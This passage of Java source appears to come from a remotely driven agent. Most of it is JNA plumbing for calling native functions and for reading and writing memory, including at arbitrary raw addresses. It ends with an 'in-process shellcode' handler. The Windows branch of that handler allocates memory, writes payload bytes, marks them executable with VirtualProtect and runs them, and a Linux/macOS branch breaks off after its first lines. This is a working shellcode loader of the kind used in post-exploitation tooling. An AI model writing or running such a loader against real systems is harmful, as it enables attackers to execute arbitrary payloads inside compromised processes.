        String fnId = argString(args, "fn_id", "").trim();
        Object[] fnRec;
        synchronized (this) { fnRec = (Object[]) funcs.get(fnId); }
        if (fnRec == null) {
            setErr(out, "handle_not_found", "function handle not found: " + fnId);
            return;
        }
        Object fn = fnRec[0];
        String retType = argString(args, "return_type", "void").trim().toLowerCase();
        boolean captureLastError = isTrue(argString(args, "capture_last_error", "0"));

        List rawArgs = args.get("native_args") instanceof List ? (List) args.get("native_args") : new ArrayList();
        Object[] jnaArgs = new Object[rawArgs.size()];
        for (int i = 0; i < rawArgs.size(); i++) {
            Object item = rawArgs.get(i);
            if (!(item instanceof Map)) {
                setErr(out, "invalid_argument", "native_args[" + i + "] must be an object with type and value");
                return;
            }
            Map spec = (Map) item;
            String t = argString(spec, "type", "string").trim().toLowerCase();
            Object v = spec.get("value");
            Object conv = convertJnaArg(t, v, out);
            if ("0".equals(argString(out, "ok", "1"))) return;
            jnaArgs[i] = conv;
        }

        if (captureLastError) {
            try { clsNative.getMethod("setLastError", new Class[]{Integer.TYPE}).invoke(null, new Object[]{new Integer(0)}); } catch (Throwable ignored) {}
        }

        Method invokeM = clsFunction.getMethod("invoke", new Class[]{Class.class, Object[].class});
        String resultStr = "void";
        String resultHex = "";
        Object rawBytesOut = null;

        if ("void".equals(retType)) {
            clsFunction.getMethod("invokeVoid", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs});
            resultStr = "void";
        } else if ("int8".equals(retType) || "uint8".equals(retType) || "byte".equals(retType)) {
            Object r = invokeM.invoke(fn, new Object[]{Byte.class, jnaArgs});
            int val = ((Number) r).byteValue();
            if ("uint8".equals(retType)) val &= 0xFF;
            resultStr = String.valueOf(val);
            resultHex = "0x" + Integer.toHexString(val & 0xFF);
        } else if ("int16".equals(retType) || "uint16".equals(retType) || "short".equals(retType)) {
            Object r = invokeM.invoke(fn, new Object[]{Short.class, jnaArgs});
            int val = ((Number) r).shortValue();
            if ("uint16".equals(retType)) val &= 0xFFFF;
            resultStr = String.valueOf(val);
            resultHex = "0x" + Integer.toHexString(val & 0xFFFF);
        } else if ("int32".equals(retType) || "int".equals(retType)) {
            int val = ((Integer) clsFunction.getMethod("invokeInt", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).intValue();
            resultStr = String.valueOf(val);
            resultHex = "0x" + Integer.toHexString(val);
        } else if ("uint32".equals(retType)) {
            int val = ((Integer) clsFunction.getMethod("invokeInt", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).intValue();
            long uval = val & 0xFFFFFFFFL;
            resultStr = String.valueOf(uval);
            resultHex = "0x" + Long.toHexString(uval);
        } else if ("int64".equals(retType) || "long".equals(retType)) {
            long val = ((Long) clsFunction.getMethod("invokeLong", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).longValue();
            resultStr = String.valueOf(val);
            resultHex = "0x" + Long.toHexString(val);
        } else if ("uint64".equals(retType)) {
            long val = ((Long) clsFunction.getMethod("invokeLong", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).longValue();
            resultStr = val >= 0L ? String.valueOf(val) : BigInteger.valueOf(val).add(BI_TWO_POW_64).toString();
            resultHex = "0x" + Long.toHexString(val);
        } else if ("float".equals(retType)) {
            float val = ((Float) clsFunction.getMethod("invokeFloat", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).floatValue();
            resultStr = Float.toString(val);
            resultHex = "0x" + Integer.toHexString(Float.floatToRawIntBits(val));
        } else if ("double".equals(retType)) {
            double val = ((Double) clsFunction.getMethod("invokeDouble", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).doubleValue();
            resultStr = Double.toString(val);
            resultHex = "0x" + Long.toHexString(Double.doubleToRawLongBits(val));
        } else if ("bool".equals(retType) || "boolean".equals(retType)) {
            int val = ((Integer) clsFunction.getMethod("invokeInt", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs})).intValue();
            resultStr = val != 0 ? "true" : "false";
        } else if ("string".equals(retType)) {
            Object r = clsFunction.getMethod("invokeString", new Class[]{Object[].class, Boolean.TYPE}).invoke(fn, new Object[]{jnaArgs, Boolean.FALSE});
            resultStr = r == null ? "null" : String.valueOf(r);
        } else if ("wide_string".equals(retType)) {
            Object r = clsFunction.getMethod("invokeString", new Class[]{Object[].class, Boolean.TYPE}).invoke(fn, new Object[]{jnaArgs, Boolean.TRUE});
            resultStr = r == null ? "null" : String.valueOf(r);
        } else if ("pointer".equals(retType)) {
            Object p = clsFunction.getMethod("invokePointer", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs});
            long addr = p == null ? 0L : pointerNativeValue(p);
            resultStr = "0x" + Long.toHexString(addr);
            resultHex = resultStr;
        } else if ("bytes".equals(retType)) {
            String rawRetLen = argString(args, "return_length", "0").trim();
            BigInteger retLenBi = parseCheckedBigInt(rawRetLen.length() == 0 ? "0" : rawRetLen, BI_ZERO, BI_INT32_MAX);
            if (retLenBi == null) {
                setErr(out, "invalid_argument", "invalid return_length: " + rawRetLen);
                return;
            }
            int retLen = retLenBi.intValue();
            Object p = clsFunction.getMethod("invokePointer", new Class[]{Object[].class}).invoke(fn, new Object[]{jnaArgs});
            if (p != null && retLen > 0) {
                int capped = Math.min(retLen, MAX_MEMORY_READ_BYTES);
                byte[] buf = (byte[]) clsPointer.getMethod("getByteArray", new Class[]{Long.TYPE, Integer.TYPE}).invoke(p, new Object[]{new Long(0L), new Integer(capped)});
                rawBytesOut = buf;
                resultHex = hexEncode(buf);
                resultStr = resultHex;
            } else {
                resultStr = "";
            }
        } else {
            setErr(out, "invalid_argument", "unsupported return_type: " + retType);
            return;
        }

        out.put("ok", "1");
        out.put("fn_id", fnId);
        out.put("symbol", String.valueOf(fnRec[2]));
        out.put("return_type", retType);
        out.put("result", resultStr);
        if (resultHex.length() > 0) out.put("result_hex", resultHex);
        if (rawBytesOut != null) out.put("result_bytes", rawBytesOut);
        if (captureLastError) {
            try {
                Object le = clsNative.getMethod("getLastError", new Class[0]).invoke(null, new Object[0]);
                out.put("last_error", String.valueOf(le));
            } catch (Throwable ignored) {}
        }
    }

    private Object convertJnaArg(String type, Object val, Map out) throws Exception {
        String s = val == null ? "" : (val instanceof byte[] ? new String((byte[]) val, "UTF-8") : String.valueOf(val));
        if ("null".equals(type)) return null;
        if ("int8".equals(type) || "byte".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_INT8_MIN, BI_INT8_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid int8 value: " + s); return null; }
            return new Byte((byte) bi.intValue());
        }
        if ("uint8".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_ZERO, BI_UINT8_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid uint8 value: " + s); return null; }
            return new Byte((byte) bi.intValue());
        }
        if ("int16".equals(type) || "short".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_INT16_MIN, BI_INT16_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid int16 value: " + s); return null; }
            return new Short((short) bi.intValue());
        }
        if ("uint16".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_ZERO, BI_UINT16_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid uint16 value: " + s); return null; }
            return new Short((short) bi.intValue());
        }
        if ("int32".equals(type) || "int".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_INT32_MIN, BI_INT32_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid int32 value: " + s); return null; }
            return new Integer(bi.intValue());
        }
        if ("uint32".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_ZERO, BI_UINT32_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid uint32 value: " + s); return null; }
            return new Integer((int) bi.longValue());
        }
        if ("int64".equals(type) || "long".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_INT64_MIN, BI_INT64_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid int64 value: " + s); return null; }
            return new Long(bi.longValue());
        }
        if ("uint64".equals(type)) {
            BigInteger bi = parseCheckedBigInt(s, BI_ZERO, BI_UINT64_MAX);
            if (bi == null) { setErr(out, "invalid_argument", "invalid uint64 value: " + s); return null; }
            return new Long(bi.longValue());
        }
        if ("float".equals(type)) {
            String tf = s.trim();
            if (tf.length() == 0) { setErr(out, "invalid_argument", "invalid float value"); return null; }
            try { return Float.valueOf(tf); }
            catch (NumberFormatException nfe) { setErr(out, "invalid_argument", "invalid float value: " + s); return null; }
        }
        if ("double".equals(type)) {
            String td = s.trim();
            if (td.length() == 0) { setErr(out, "invalid_argument", "invalid double value"); return null; }
            try { return Double.valueOf(td); }
            catch (NumberFormatException nfe) { setErr(out, "invalid_argument", "invalid double value: " + s); return null; }
        }
        if ("bool".equals(type) || "boolean".equals(type)) {
            String tb = s.trim();
            if ("1".equals(tb) || "true".equalsIgnoreCase(tb) || "yes".equalsIgnoreCase(tb)) return new Integer(1);
            if ("0".equals(tb) || "false".equalsIgnoreCase(tb) || "no".equalsIgnoreCase(tb)) return new Integer(0);
            setErr(out, "invalid_argument", "invalid boolean value: " + s);
            return null;
        }
        if ("string".equals(type)) return s;
        if ("wide_string".equals(type)) {
            return clsWString.getConstructor(new Class[]{String.class}).newInstance(new Object[]{s});
        }
        if ("bytes".equals(type)) {
            if (val instanceof byte[]) return val;
            byte[] decoded = decodeBytesChecked(s, out);
            return decoded;
        }
        if ("pointer".equals(type)) {
            String trimmed = s.trim();
            if (trimmed.length() == 0 || "0".equals(trimmed) || "0x0".equalsIgnoreCase(trimmed) || "null".equalsIgnoreCase(trimmed)) {
                return null;
            }
            if (trimmed.startsWith("mem_") || trimmed.startsWith("str_")) {
                Object[] rec;
                synchronized (this) { rec = (Object[]) mems.get(trimmed); }
                if (rec == null) {
                    setErr(out, "handle_not_found", "memory handle not found: " + trimmed);
                    return null;
                }
                return rec[0];
            }
            BigInteger addrBi = parseCheckedBigInt(trimmed, BI_ONE, BI_UINT64_MAX);
            if (addrBi == null) {
                setErr(out, "invalid_argument", "invalid pointer address: " + trimmed);
                return null;
            }
            return clsPointer.getConstructor(new Class[]{Long.TYPE}).newInstance(new Object[]{new Long(addrBi.longValue())});
        }
        setErr(out, "invalid_argument", "unsupported native arg type: " + type);
        return null;
    }

    // ==================== Memory & String Handles ====================

    private void handleAlloc(Map args, Map out, boolean isString) throws Exception {
        long size;
        byte[] initUtf8 = null;
        boolean wide = isTrue(argString(args, "wide", "0"));
        String initStr = argString(args, "value", "");
        int ws = this.wcharSize == 4 ? 4 : 2;
        if (isString) {
            if (wide) {
                size = ((long) initStr.length() + 1L) * (long) ws;
            } else {
                initUtf8 = utf8Bytes(initStr);
                size = (long) initUtf8.length + 1L;
            }
        } else {
            BigInteger sizeBi = parseCheckedBigInt(argString(args, "size", ""), BI_ONE, BI_INT64_MAX);
            if (sizeBi == null) {
                setErr(out, "invalid_argument", "alloc size must be a positive integer");
                return;
            }
            size = sizeBi.longValue();
        }
        if (size > MAX_SINGLE_ALLOC_BYTES) {
            setErr(out, "allocation_limit_exceeded", "single allocation " + size + " exceeds 16 MiB limit");
            return;
        }
        synchronized (this) {
            if (!installed) {
                setErr(out, "jna_not_installed", "JNA runtime is not installed");
                return;
            }
            if (size > MAX_TOTAL_ALLOC_BYTES - totalAllocated) {
                setErr(out, "allocation_limit_exceeded", "total host allocations would exceed 64 MiB limit");
                return;
            }
            totalAllocated += size;
        }

        Object mem = null;
        boolean committed = false;
        String id = (isString ? "str_" : "mem_") + randomHex(8);
        try {
            Constructor ctor = clsMemory.getConstructor(new Class[]{Long.TYPE});
            mem = ctor.newInstance(new Object[]{new Long(size)});
            clsMemory.getMethod("clear", new Class[0]).invoke(mem, new Object[0]);
            if (isString) {
                if (wide) {
                    clsMemory.getMethod("setWideString", new Class[]{Long.TYPE, String.class})
                            .invoke(mem, new Object[]{new Long(0L), initStr});
                } else if (initUtf8 != null && initUtf8.length > 0) {
                    clsMemory.getMethod("write", new Class[]{Long.TYPE, byte[].class, Integer.TYPE, Integer.TYPE})
                            .invoke(mem, new Object[]{new Long(0L), initUtf8, new Integer(0), new Integer(initUtf8.length)});
                }
            }
            synchronized (this) {
                if (!installed) {
                    setErr(out, "jna_not_installed", "JNA runtime uninstalled during allocation");
                    return;
                }
                mems.put(id, new Object[]{mem, new Long(size), isString ? (wide ? "wide_string" : "string") : "memory"});
                committed = true;
            }
        } finally {
            if (!committed) {
                synchronized (this) {
                    totalAllocated -= size;
                    if (totalAllocated < 0L) totalAllocated = 0L;
                }
                if (mem != null) {
                    try { mem.getClass().getMethod("close", new Class[0]).invoke(mem, new Object[0]); } catch (Throwable ignored) {}
                }
            }
        }
        long addr = pointerNativeValue(mem);
        out.put("ok", "1");
        out.put(isString ? "str_id" : "mem_id", id);
        out.put("handle_id", id);
        out.put("size", String.valueOf(size));
        out.put("address", "0x" + Long.toHexString(addr));
    }

    private Object resolvePointer(Map args, Map out, long[] capHolder, boolean[] isHandleHolder) throws Exception {
        String id = argString(args, "mem_id", "").trim();
        if (id.length() == 0) id = argString(args, "str_id", "").trim();
        if (id.length() == 0) id = argString(args, "handle_id", "").trim();
        if (id.length() > 0) {
            Object[] rec;
            synchronized (this) { rec = (Object[]) mems.get(id); }
            if (rec == null) {
                setErr(out, "handle_not_found", "memory handle not found: " + id);
                return null;
            }
            if (capHolder != null) capHolder[0] = ((Long) rec[1]).longValue();
            if (isHandleHolder != null) isHandleHolder[0] = true;
            return rec[0];
        }
        String addrRaw = argString(args, "address", "").trim();
        if (addrRaw.length() > 0) {
            BigInteger addrBi = parseCheckedBigInt(addrRaw, BI_ONE, BI_UINT64_MAX);
            if (addrBi == null) {
                setErr(out, "invalid_argument", "valid non-zero address required: " + addrRaw);
                return null;
            }
            if (capHolder != null) capHolder[0] = MAX_MEMORY_READ_BYTES;
            if (isHandleHolder != null) isHandleHolder[0] = false;
            return clsPointer.getConstructor(new Class[]{Long.TYPE}).newInstance(new Object[]{new Long(addrBi.longValue())});
        }
        setErr(out, "invalid_argument", "mem_id, str_id, or address is required");
        return null;
    }

    private void handleReadMemory(Map args, Map out) throws Exception {
        long[] capHolder = new long[1];
        boolean[] isHandle = new boolean[1];
        Object ptr = resolvePointer(args, out, capHolder, isHandle);
        if (ptr == null) return;

        String rawOff = argString(args, "offset", "0").trim();
        BigInteger offBi = parseCheckedBigInt(rawOff.length() == 0 ? "0" : rawOff, BI_ZERO, BI_INT64_MAX);
        if (offBi == null) {
            setErr(out, "invalid_argument", "invalid offset: " + rawOff);
            return;
        }
        long offset = offBi.longValue();
        long cap = capHolder[0];
        if (isHandle[0] && (offset < 0L || offset > cap)) {
            setErr(out, "invalid_argument", "memory read offset out of bounds (offset=" + offset + ", capacity=" + cap + ")");
            return;
        }

        String rawLen = argString(args, "length", "").trim();
        long len;
        if (rawLen.length() == 0) {
            len = isHandle[0] ? Math.min(cap - offset, 256L) : 64L;
        } else {
            BigInteger lenBi = parseCheckedBigInt(rawLen, BI_ZERO, BI_INT64_MAX);
            if (lenBi == null) {
                setErr(out, "invalid_argument", "invalid length: " + rawLen);
                return;
            }
            len = lenBi.longValue();
        }
        if (isHandle[0] && (offset < 0L || len < 0L || offset > cap || len > cap - offset)) {
            setErr(out, "invalid_argument", "memory read out of bounds (offset=" + offset + ", length=" + len + ", capacity=" + cap + ")");
            return;
        }
        int readLen = len > (long) MAX_MEMORY_READ_BYTES ? MAX_MEMORY_READ_BYTES : (int) len;
        byte[] buf = readLen == 0
                ? new byte[0]
                : (byte[]) clsPointer.getMethod("getByteArray", new Class[]{Long.TYPE, Integer.TYPE})
                        .invoke(ptr, new Object[]{new Long(offset), new Integer(readLen)});
        out.put("ok", "1");
        out.put("length", String.valueOf(buf.length));
        out.put("hex", hexEncode(buf));
        out.put("data", buf);
    }

    private void handleWriteMemory(Map args, Map out) throws Exception {
        long[] capHolder = new long[1];
        boolean[] isHandle = new boolean[1];
        Object ptr = resolvePointer(args, out, capHolder, isHandle);
        if (ptr == null) return;

        String rawOff = argString(args, "offset", "0").trim();
        BigInteger offBi = parseCheckedBigInt(rawOff.length() == 0 ? "0" : rawOff, BI_ZERO, BI_INT64_MAX);
        if (offBi == null) {
            setErr(out, "invalid_argument", "invalid offset: " + rawOff);
            return;
        }
        long offset = offBi.longValue();

        byte[] data;
        if (args.get("data") instanceof byte[]) {
            data = (byte[]) args.get("data");
        } else {
            String hexRaw = argString(args, "hex", "").trim();
            String b64Raw = argString(args, "data_b64", "").trim();
            if (hexRaw.length() > 0) {
                data = decodeHexStrict(hexRaw, out);
                if (data == null) return;
            } else if (b64Raw.length() > 0) {
                data = decodeBase64Strict(b64Raw, out);
                if (data == null) return;
            } else {
                setErr(out, "invalid_argument", "data, hex, or data_b64 payload is required");
                return;
            }
        }
        if (data == null || data.length == 0) {
            setErr(out, "invalid_argument", "non-empty data payload required");
            return;
        }
        long len = (long) data.length;
        long cap = capHolder[0];
        if (isHandle[0] && (offset < 0L || len < 0L || offset > cap || len > cap - offset)) {
            setErr(out, "invalid_argument", "memory write out of bounds (offset=" + offset + ", length=" + len + ", capacity=" + cap + ")");
            return;
        }
        clsPointer.getMethod("write", new Class[]{Long.TYPE, byte[].class, Integer.TYPE, Integer.TYPE})
                .invoke(ptr, new Object[]{new Long(offset), data, new Integer(0), new Integer(data.length)});
        out.put("ok", "1");
        out.put("written", String.valueOf(data.length));
    }

    private void handleReadString(Map args, Map out) throws Exception {
        long[] capHolder = new long[1];
        boolean[] isHandle = new boolean[1];
        Object ptr = resolvePointer(args, out, capHolder, isHandle);
        if (ptr == null) return;

        String rawOff = argString(args, "offset", "0").trim();
        BigInteger offBi = parseCheckedBigInt(rawOff.length() == 0 ? "0" : rawOff, BI_ZERO, BI_INT64_MAX);
        if (offBi == null) {
            setErr(out, "invalid_argument", "invalid offset: " + rawOff);
            return;
        }
        long offset = offBi.longValue();
        boolean wide = isTrue(argString(args, "wide", "0"));
        int ws = this.wcharSize == 4 ? 4 : 2;
        int unit = wide ? ws : 1;

        int scanLen;
        if (isHandle[0]) {
            long cap = capHolder[0];
            if (offset < 0L || offset > cap || (long) unit > cap - offset) {
                setErr(out, "invalid_argument", "read_string offset out of bounds (offset=" + offset + ", capacity=" + cap + ")");
                return;
            }
            long avail = cap - offset;
            scanLen = (int) Math.min(avail, (long) MAX_MEMORY_READ_BYTES);
        } else {
            String rawMax = argString(args, "max_bytes", "4096").trim();
            BigInteger maxBi = parseCheckedBigInt(rawMax.length() == 0 ? "4096" : rawMax, BI_ONE, BigInteger.valueOf((long) MAX_MEMORY_READ_BYTES));
            scanLen = maxBi != null ? maxBi.intValue() : 4096;
        }

        byte[] raw = (byte[]) clsPointer.getMethod("getByteArray", new Class[]{Long.TYPE, Integer.TYPE})
                .invoke(ptr, new Object[]{new Long(offset), new Integer(scanLen)});
        boolean foundNull = false;
        String decoded;
        if (!wide) {
            int end = raw.length;
            for (int i = 0; i < raw.length; i++) {
                if (raw[i] == 0) {
                    end = i;
                    foundNull = true;
                    break;
                }
            }
            decoded = new String(raw, 0, end, "UTF-8");
        } else {
            boolean bigEndian = ByteOrder.nativeOrder().equals(ByteOrder.BIG_ENDIAN);
            StringBuffer sb = new StringBuffer();
            if (ws == 4) {
                for (int i = 0; i + 4 <= raw.length; i += 4) {
                    int cp;
                    if (bigEndian) {
                        cp = ((raw[i] & 0xFF) << 24)
                                | ((raw[i + 1] & 0xFF) << 16)
                                | ((raw[i + 2] & 0xFF) << 8)
                                | (raw[i + 3] & 0xFF);
                    } else {
                        cp = (raw[i] & 0xFF)
                                | ((raw[i + 1] & 0xFF) << 8)
                                | ((raw[i + 2] & 0xFF) << 16)
                                | ((raw[i + 3] & 0xFF) << 24);
                    }
                    if (cp == 0) {
                        foundNull = true;
                        break;
                    }
                    if (cp >= 0 && cp <= 0x10FFFF) {
                        sb.append(Character.toChars(cp));
                    } else {
                        sb.append('\uFFFD');
                    }
                }
            } else {
                for (int i = 0; i + 2 <= raw.length; i += 2) {
                    int cu;
                    if (bigEndian) {
                        cu = ((raw[i] & 0xFF) << 8) | (raw[i + 1] & 0xFF);
                    } else {
                        cu = (raw[i] & 0xFF) | ((raw[i + 1] & 0xFF) << 8);
                    }
                    if (cu == 0) {
                        foundNull = true;
                        break;
                    }
                    sb.append((char) cu);
                }
            }
            decoded = sb.toString();
        }
        out.put("ok", "1");
        out.put("value", decoded);
        out.put("terminated", foundNull ? "1" : "0");
    }

    private void handleWriteString(Map args, Map out) throws Exception {
        long[] capHolder = new long[1];
        boolean[] isHandle = new boolean[1];
        Object ptr = resolvePointer(args, out, capHolder, isHandle);
        if (ptr == null) return;

        String rawOff = argString(args, "offset", "0").trim();
        BigInteger offBi = parseCheckedBigInt(rawOff.length() == 0 ? "0" : rawOff, BI_ZERO, BI_INT64_MAX);
        if (offBi == null) {
            setErr(out, "invalid_argument", "invalid offset: " + rawOff);
            return;
        }
        long offset = offBi.longValue();
        boolean wide = isTrue(argString(args, "wide", "0"));
        String val = argString(args, "value", "");
        int ws = this.wcharSize == 4 ? 4 : 2;
        byte[] utf8 = wide ? null : utf8Bytes(val);
        long needed = wide ? (((long) val.length() + 1L) * (long) ws) : ((long) utf8.length + 1L);

        long cap = capHolder[0];
        if (isHandle[0] && (offset < 0L || needed < 0L || offset > cap || needed > cap - offset)) {
            setErr(out, "invalid_argument", "write_string out of bounds (offset=" + offset + ", needed=" + needed + ", capacity=" + cap + ")");
            return;
        }
        if (wide) {
            clsPointer.getMethod("setWideString", new Class[]{Long.TYPE, String.class})
                    .invoke(ptr, new Object[]{new Long(offset), val});
        } else {
            byte[] withNull = new byte[utf8.length + 1];
            System.arraycopy(utf8, 0, withNull, 0, utf8.length);
            clsPointer.getMethod("write", new Class[]{Long.TYPE, byte[].class, Integer.TYPE, Integer.TYPE})
                    .invoke(ptr, new Object[]{new Long(offset), withNull, new Integer(0), new Integer(withNull.length)});
        }
        out.put("ok", "1");
        out.put("value", val);
    }

    private void handleFree(Map args, Map out) {
        String id = argString(args, "mem_id", "").trim();
        if (id.length() == 0) id = argString(args, "str_id", "").trim();
        if (id.length() == 0) id = argString(args, "handle_id", "").trim();
        Object[] rec;
        synchronized (this) {
            rec = (Object[]) mems.remove(id);
            if (rec != null) {
                totalAllocated -= ((Long) rec[1]).longValue();
                if (totalAllocated < 0L) totalAllocated = 0L;
            }
        }
        if (rec == null) {
            setErr(out, "handle_not_found", "memory handle not found: " + id);
            return;
        }
        try { rec[0].getClass().getMethod("close", new Class[0]).invoke(rec[0], new Object[0]); } catch (Throwable ignored) {}
        out.put("ok", "1");
        out.put("freed", id);
    }

    private void handleReleaseLibrary(Map args, Map out) {
        String libId = argString(args, "lib_id", "").trim();
        Object nl;
        synchronized (this) {
            nl = libs.remove(libId);
            libNames.remove(libId);
            if (nl != null) {
                for (Iterator it = funcs.entrySet().iterator(); it.hasNext();) {
                    Map.Entry e = (Map.Entry) it.next();
                    if (libId.equals(String.valueOf(((Object[]) e.getValue())[1]))) {
                        it.remove();
                    }
                }
            }
        }
        if (nl == null) {
            setErr(out, "handle_not_found", "library handle not found: " + libId);
            return;
        }
        try { nl.getClass().getMethod("dispose", new Class[0]).invoke(nl, new Object[0]); } catch (Throwable ignored) {}
        out.put("ok", "1");
        out.put("released", libId);
    }

    private void handleListHandles(Map out) {
        List libList = new ArrayList();
        List fnList = new ArrayList();
        List memList = new ArrayList();
        synchronized (this) {
            for (Iterator it = libNames.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                Map m = new LinkedHashMap();
                m.put("lib_id", String.valueOf(e.getKey()));
                m.put("path", String.valueOf(e.getValue()));
                libList.add(m);
            }
            for (Iterator it = funcs.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                Object[] r = (Object[]) e.getValue();
                Map m = new LinkedHashMap();
                m.put("fn_id", String.valueOf(e.getKey()));
                m.put("lib_id", String.valueOf(r[1]));
                m.put("symbol", String.valueOf(r[2]));
                fnList.add(m);
            }
            for (Iterator it = mems.entrySet().iterator(); it.hasNext();) {
                Map.Entry e = (Map.Entry) it.next();
                Object[] r = (Object[]) e.getValue();
                Map m = new LinkedHashMap();
                m.put("handle_id", String.valueOf(e.getKey()));
                m.put("kind", String.valueOf(r[2]));
                m.put("size", String.valueOf(r[1]));
                try { m.put("address", "0x" + Long.toHexString(pointerNativeValue(r[0]))); } catch (Throwable ignored) {}
                memList.add(m);
            }
        }
        out.put("ok", "1");
        out.put("libraries", libList);
        out.put("functions", fnList);
        out.put("memory", memList);
        out.put("total_allocated_bytes", String.valueOf(totalAllocated));
    }

    // ==================== Phase 4b optional in-process shellcode ====================

    private static Object sizeArg(long v, int ptrSize) {
        return ptrSize == 4 ? (Object) new Integer((int) v) : (Object) new Long(v);
    }

    private void handleInProcessShellcode(Map args, Map out) throws Exception {
        byte[] payload = args.get("payload") instanceof byte[] ? (byte[]) args.get("payload") : null;
        if (payload == null || payload.length == 0) {
            setErr(out, "invalid_argument", "shellcode payload bytes required");
            return;
        }
        String rawEntry = argString(args, "entry_offset", "0").trim();
        BigInteger entryBi = parseCheckedBigInt(rawEntry.length() == 0 ? "0" : rawEntry, BI_ZERO, BI_INT32_MAX);
        if (entryBi == null) {
            setErr(out, "invalid_argument", "invalid entry_offset: " + rawEntry);
            return;
        }
        int entryOffset = entryBi.intValue();
        if (entryOffset < 0 || entryOffset >= payload.length) {
            setErr(out, "invalid_argument", "entry_offset out of bounds");
            return;
        }
        int ptrSize = this.pointerSize == 4 ? 4 : 8;
        String normOs = normalizeOs(System.getProperty("os.name", ""));
        Method getInst = clsNativeLibrary.getMethod("getInstance", new Class[]{String.class});
        Method getFunc = clsNativeLibrary.getMethod("getFunction", new Class[]{String.class});
        Method invokeLong = clsFunction.getMethod("invokeLong", new Class[]{Object[].class});
        Method invokeInt = clsFunction.getMethod("invokeInt", new Class[]{Object[].class});
        Method invokeVoid = clsFunction.getMethod("invokeVoid", new Class[]{Object[].class});
        Method invokePtr = clsFunction.getMethod("invokePointer", new Class[]{Object[].class});
        Method getFnPtr = clsFunction.getMethod("getFunction", new Class[]{clsPointer});
        Method writeM = clsPointer.getMethod("write", new Class[]{Long.TYPE, byte[].class, Integer.TYPE, Integer.TYPE});
        Method shareM = clsPointer.getMethod("share", new Class[]{Long.TYPE});

        if ("windows".equals(normOs)) {
            Object k32;
            if (ptrSize == 4 && jnaLoader != null) {
                Map opts = new LinkedHashMap();
                try {
                    Class libCls = Class.forName("com.sun.jna.Library", true, jnaLoader);
                    Class stdCls = Class.forName("com.sun.jna.win32.StdCallLibrary", true, jnaLoader);
                    opts.put(libCls.getField("OPTION_CALLING_CONVENTION").get(null),
                            stdCls.getField("STDCALL_CONVENTION").get(null));
                    opts.put(libCls.getField("OPTION_FUNCTION_MAPPER").get(null),
                            stdCls.getField("FUNCTION_MAPPER").get(null));
                } catch (Throwable ignored) {}
                Method getInstOpts = clsNativeLibrary.getMethod("getInstance", new Class[]{String.class, Map.class});
                k32 = getInstOpts.invoke(null, new Object[]{"kernel32", opts});
            } else {
                k32 = getInst.invoke(null, new Object[]{"kernel32"});
            }
            Object vAlloc = getFunc.invoke(k32, new Object[]{"VirtualAlloc"});
            Object vProt = getFunc.invoke(k32, new Object[]{"VirtualProtect"});
            Object vFree = getFunc.invoke(k32, new Object[]{"VirtualFree"});
            Object fCache = getFunc.invoke(k32, new Object[]{"FlushInstructionCache"});
            Object curProc = getFunc.invoke(k32, new Object[]{"GetCurrentProcess"});
            Object mem = invokePtr.invoke(vAlloc, new Object[]{new Object[]{null, sizeArg((long) payload.length, ptrSize), new Integer(0x3000), new Integer(0x04)}});
            if (mem == null || pointerNativeValue(mem) == 0L) {
                setErr(out, "mem_protect_failed", "VirtualAlloc RW failed");
                return;
            }
            Object oldProt = null;
            try {
                writeM.invoke(mem, new Object[]{new Long(0L), payload, new Integer(0), new Integer(payload.length)});
                Object procH = invokePtr.invoke(curProc, new Object[]{new Object[0]});
                invokeInt.invoke(fCache, new Object[]{new Object[]{procH, mem, sizeArg((long) payload.length, ptrSize)}});
                oldProt = clsMemory.getConstructor(new Class[]{Long.TYPE}).newInstance(new Object[]{new Long(4L)});
                int vpOk = ((Integer) invokeInt.invoke(vProt, new Object[]{new Object[]{mem, sizeArg((long) payload.length, ptrSize), new Integer(0x20), oldProt}})).intValue();
                if (vpOk == 0) {
                    setErr(out, "mem_protect_failed", "VirtualProtect RX failed");
                    return;
                }
                Object entryPtr = shareM.invoke(mem, new Object[]{new Long(entryOffset)});
                Object scFn = getFnPtr.invoke(null, new Object[]{entryPtr});
                long rc = ptrSize == 4
                        ? (long) ((Integer) invokeInt.invoke(scFn, new Object[]{new Object[]{null, sizeArg(0L, ptrSize)}})).intValue()
                        : ((Long) invokeLong.invoke(scFn, new Object[]{new Object[]{null, sizeArg(0L, ptrSize)}})).longValue();
                out.put("ok", "1");
                out.put("execution_mode", "in_process");
                out.put("exit_code", String.valueOf((int) (rc & 0xFFL)));
                out.put("return_value", String.valueOf(rc));
            } finally {
                if (oldProt != null) {
                    try { oldProt.getClass().getMethod("close", new Class[0]).invoke(oldProt, new Object[0]); } catch (Throwable ignored) {}
                }
                try { invokeInt.invoke(vFree, new Object[]{new Object[]{mem, sizeArg(0L, ptrSize), new Integer(0x8000)}}); } catch (Throwable ignored) {}
            }
            return;
        }

        // POSIX (Linux / macOS): standard W^X mmap(RW) + mprotect(RX) only (no JNI-unsafe MAP_JIT toggle)
        Object libc = getInst.invoke(null, new Object[]{"c"});
        Object mmapFn = getFunc.invoke(libc, new Object[]{"mmap"});
